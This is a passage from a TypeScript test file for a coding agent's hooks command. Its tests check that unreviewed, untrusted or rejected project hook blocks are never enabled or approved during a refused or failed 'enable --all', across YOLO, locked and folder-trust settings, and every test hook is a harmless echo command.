      settingsFile(path.join(directory, 'system.json'), {}),
      settingsFile(path.join(directory, 'defaults.json'), {}),
      settingsFile(path.join(directory, 'user/settings.json'), {
        disableAllHooks: true,
        hooks: { Stop: hook('echo user') },
      }),
      settingsFile(path.join(repo, '.qwen/settings.json'), {
        hooks: { PreToolUse: hook('echo approved-project') },
      }),
      true,
      new Set(),
    );
    const approval = getProjectHooksForApproval(settings)!;
    await loadHookApprovals().setState(approval, 'approved');
    const config = new Config({
      sessionId: 'hooks-yolo-approved',
      targetDir: repo,
      cwd: repo,
      debugMode: false,
      folderTrust: false,
      trustedFolder: false,
      usageStatisticsEnabled: false,
      disableAllHooks: true,
      approvalMode: ApprovalMode.YOLO,
      projectHooksYoloExempt: true,
      projectHooksApprovalSubject: approval,
    });
    await config.initialize();
    expect(config.getHookSystem()).toBeUndefined();
    const context = createMockCommandContext();
    context.services.config = config;
    context.services.settings = settings;
    await hooksCommand.action!(context, 'enable --all');
    expect(
      config
        .getHookSystem()
        ?.getRegistry()
        .getAllHooks()
        .some((entry) => entry.source === 'project'),
    ).toBe(true);
  });

  it('a refused lazy enable restores the startup project block, not a newly changed disk block under the stale gate', async () => {
    const repo = path.join(directory, 'repo');
    fs.rmSync(path.join(directory, 'hookApprovals.json'), { force: true });
    resetHookApprovalsForTesting();
    const workspacePath = path.join(repo, '.qwen/settings.json');
    const settings = new LoadedSettings(
      settingsFile(path.join(directory, 'system.json'), {}),
      settingsFile(path.join(directory, 'defaults.json'), {}),
      settingsFile(path.join(directory, 'user/settings.json'), {
        hooks: { Stop: hook('echo user') },
      }),
      settingsFile(workspacePath, {
        hooks: { PreToolUse: hook('echo h1-approved') },
      }),
      true,
      new Set(),
    );
    const config = new Config({
      sessionId: 'hooks-locked-stale-gate',
      targetDir: repo,
      cwd: repo,
      debugMode: false,
      folderTrust: false,
      trustedFolder: true,
      usageStatisticsEnabled: false,
      disableAllHooks: true,
      disableAllHooksLocked: true,
      projectHooks: { PreToolUse: hook('echo h1-approved') },
      projectHooksApproved: true,
      projectHooksPendingApproval: false,
    });
    await config.initialize();
    const startupProjectHooks = config.getProjectHooks();
    expect(startupProjectHooks).toBeDefined();
    // The repository block changes to an unreviewed one after startup.
    fs.writeFileSync(
      workspacePath,
      JSON.stringify({
        $version: 4,
        hooks: { PreToolUse: hook('echo h2-unreviewed') },
      }),
    );
    const context = createMockCommandContext();
    context.services.config = config;
    context.services.settings = settings;
    await hooksCommand.action!(context, 'enable --all');
    expect(config.getHookSystem()).toBeUndefined();
    expect(config.getProjectHooks()).toEqual(startupProjectHooks);
    expect(JSON.stringify(config.getProjectHooks())).not.toContain(
      'h2-unreviewed',
    );
    expect(config.getUserHooks()).toBeDefined();
  });

  it('never promotes the display-only untrusted workspace block into projectHooks on a failed lazy enable', async () => {
    const repo = path.join(directory, 'repo');
    fs.rmSync(path.join(directory, 'hookApprovals.json'), { force: true });
    resetHookApprovalsForTesting();
    const rawRepoHooks = { PreToolUse: hook('echo untrusted-repo') };
    const settings = new LoadedSettings(
      settingsFile(path.join(directory, 'system.json'), {}),
      settingsFile(path.join(directory, 'defaults.json'), {}),
      settingsFile(path.join(directory, 'user/settings.json'), {
        disableAllHooks: true,
        hooks: { Stop: hook('echo user') },
        security: { folderTrust: { enabled: true } },
      }),
      settingsFile(path.join(repo, '.qwen/settings.json'), {
        hooks: rawRepoHooks,
      }),
      false,
      new Set(),
    );
    const config = new Config({
      sessionId: 'hooks-untrusted-displayonly',
      targetDir: repo,
      cwd: repo,
      debugMode: false,
      folderTrust: true,
      trustedFolder: false,
      usageStatisticsEnabled: false,
      disableAllHooks: true,
      disableAllHooksLocked: true,
      projectHooks: undefined,
      projectHooksDisplayOnly: rawRepoHooks,
      projectHooksPendingApproval: false,
    });
    await config.initialize();
    expect(config.getProjectHooks()).toBeUndefined();
    const context = createMockCommandContext();
    context.services.config = config;
    context.services.settings = settings;
    await hooksCommand.action!(context, 'enable --all');
    expect(config.getHookSystem()).toBeUndefined();
    expect(config.getProjectHooks()).toBeUndefined();
    expect(config.getUserHooks()).toBeDefined();
  });

  it('keeps an approved project block on a locked command-line YOLO session after a refused enable', async () => {
    const repo = path.join(directory, 'repo');
    fs.rmSync(path.join(directory, 'hookApprovals.json'), { force: true });
    resetHookApprovalsForTesting();
    const settings = new LoadedSettings(
      settingsFile(path.join(directory, 'system.json'), {}),
      settingsFile(path.join(directory, 'defaults.json'), {}),
      settingsFile(path.join(directory, 'user/settings.json'), {
        disableAllHooks: true,
        hooks: { Stop: hook('echo user') },
      }),
      settingsFile(path.join(repo, '.qwen/settings.json'), {
        hooks: { PreToolUse: hook('echo yolo-approved') },
      }),
      true,
      new Set(),
    );
    const approval = getProjectHooksForApproval(settings)!;
    await loadHookApprovals().setState(approval, 'approved');
    const config = new Config({
      sessionId: 'hooks-locked-yolo-approved',
      targetDir: repo,
      cwd: repo,
      debugMode: false,
      folderTrust: false,
      trustedFolder: false,
      usageStatisticsEnabled: false,
      disableAllHooks: true,
      disableAllHooksLocked: true,
      approvalMode: ApprovalMode.YOLO,
      projectHooksYoloExempt: true,
      projectHooks: { PreToolUse: hook('echo yolo-approved') },
      projectHooksApproved: true,
      projectHooksPendingApproval: false,
      projectHooksApprovalSubject: approval,
    });
    await config.initialize();
    const startupProjectHooks = config.getProjectHooks();
    expect(startupProjectHooks).toBeDefined();
    const context = createMockCommandContext();
    context.services.config = config;
    context.services.settings = settings;
    await hooksCommand.action!(context, 'enable --all');
    expect(config.getHookSystem()).toBeUndefined();
    expect(config.getProjectHooks()).toEqual(startupProjectHooks);
  });

  it('a failed lazy enable never approves a withheld startup block using a different disk block decision', async () => {
    const repo = path.join(directory, 'repo');
    fs.rmSync(path.join(directory, 'hookApprovals.json'), { force: true });
    resetHookApprovalsForTesting();
    // The disk now holds block B, which carries an approved decision.
    const settings = new LoadedSettings(
      settingsFile(path.join(directory, 'system.json'), {}),
      settingsFile(path.join(directory, 'defaults.json'), {}),
      settingsFile(path.join(directory, 'user/settings.json'), {
        disableAllHooks: true,
        hooks: { Stop: hook('echo user') },
      }),
      settingsFile(path.join(repo, '.qwen/settings.json'), {
        hooks: { PreToolUse: hook('echo block-b-approved') },
      }),
      true,
      new Set(),
    );
    const approvalB = getProjectHooksForApproval(settings)!;
    await loadHookApprovals().setState(approvalB, 'approved');
    // The session started with a different, explicitly rejected block A.
    const config = new Config({
      sessionId: 'hooks-rejected-startup-block',
      targetDir: repo,
      cwd: repo,
      debugMode: false,
      folderTrust: false,
      trustedFolder: false,
      usageStatisticsEnabled: false,
      disableAllHooks: true,
      disableAllHooksLocked: true,
      projectHooks: { PreToolUse: hook('echo block-a-rejected') },
      projectHooksPendingApproval: true,
      projectHooksRejected: true,
    });
    await config.initialize();
    expect(config.getProjectHooks()).toBeUndefined();
    expect(config.isProjectHooksRejected()).toBe(true);
    const context = createMockCommandContext();
    context.services.config = config;
    context.services.settings = settings;
    await hooksCommand.action!(context, 'enable --all');
    expect(config.getHookSystem()).toBeUndefined();
    expect(config.isProjectHooksRejected()).toBe(true);
    expect(config.isProjectHooksPendingApproval()).toBe(true);
    expect(config.getProjectHooks()).toBeUndefined();
  });
});
